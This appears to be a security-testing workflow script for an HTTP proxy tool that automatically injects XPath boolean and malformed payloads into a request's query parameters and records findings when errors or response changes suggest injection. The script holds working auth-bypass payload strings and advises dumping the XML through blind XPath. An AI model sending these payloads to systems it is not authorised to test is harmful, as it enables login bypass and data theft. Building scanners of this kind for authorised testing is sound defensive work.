/**
 * ============================================================================
 *  ACTIVE WORKFLOW — XPath Injection Prober
 * ============================================================================
 *  WHAT IT DOES
 *    Injects XPath boolean/true payloads ( ' or '1'='1 ,  ' or 1=1 or '' =' )
 *    and malformed expressions into params; flags XPath error signatures or a
 *    true-condition response change (classic auth bypass on XML-backed logins).
 *    Covers OWASP XPath Injection Prevention.
 *
 *  HOW TO RUN  (ACTIVE — right-click a login/search request)
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("no request"); return; }
  const bodyStr = (b) => { try { if (b && b.toText) return b.toText(); if (b && b.toRaw) return sdk.asString(b.toRaw()); return b ? sdk.asString(b) : ""; } catch (e) { return ""; } };
  const errRe = /(XPath|XPathException|SelectNodes|System\.Xml\.XPath|MS\.Internal\.Xml|org\.apache\.xpath|xmlXPathEval|Expected node|Invalid expression)/i;
  const trues = ["' or '1'='1", "' or 1=1 or ''='", "x' or name()='username' or 'x'='y"];
  const broken = ["'", "\"", "' and count(/*)=1 and '1'='1"];
  const params = (request.getQuery() || "").split("&").filter(Boolean).map((p) => p.split("=")[0]);
  if (!params.length) { sdk.console.log("XPath: no query params (try the login body manually)."); return; }
  let base; try { base = await sdk.requests.send(request.toSpec()); } catch (e) { sdk.console.log("XPath: baseline failed"); return; }
  const baseLen = bodyStr(base.response.getBody()).length, baseCode = base.response.getCode();
  const send = async (name, pl) => { const spec = request.toSpec(); const parts = (request.getQuery() || "").split("&").filter(Boolean).filter((p) => p.split("=")[0] !== name); parts.push(name + "=" + encodeURIComponent(pl)); try { spec.setQuery(parts.join("&")); } catch (e) {} return sdk.requests.send(spec); };
  let hit = false;
  for (const name of params) {
    for (const pl of broken) { let res; try { res = await send(name, pl); } catch (e) { continue; } if (errRe.test(bodyStr(res.response.getBody()))) { hit = true; sdk.console.log(`[XPath] error on "${name}": ${pl}`); await sdk.findings.create({ title: `XPath injection (error) — "${name}"`, description: `"${name}" on ${request.getPath()} (${request.getHost()}) produced an XPath error for ${pl}. Test boolean auth-bypass + blind XPath to dump the XML. Fix: parameterise XPath / escape. See payloads/ldap-xpath/.`, reporter: "Active: XPath Injection", request: res.request }); break; } }
    if (hit) break;
    for (const pl of trues) { let res; try { res = await send(name, pl); } catch (e) { continue; } const len = bodyStr(res.response.getBody()).length, code = res.response.getCode(); if (Math.abs(len - baseLen) > Math.max(60, baseLen * 0.3) || (code !== baseCode && code < 400)) { hit = true; sdk.console.log(`[XPath] true-condition change on "${name}": ${pl}`); await sdk.findings.create({ title: `Possible XPath injection — "${name}"`, description: `Boolean payload on "${name}" (${pl}) changed the response (${baseCode}/${baseLen} -> ${code}/${len}) on ${request.getPath()} (${request.getHost()}) — possible XPath auth bypass. Verify. See payloads/ldap-xpath/.`, reporter: "Active: XPath Injection", request: res.request }); break; } }
    if (hit) break;
  }
  if (!hit) sdk.console.log("XPath: no error or true-condition change observed.");
}
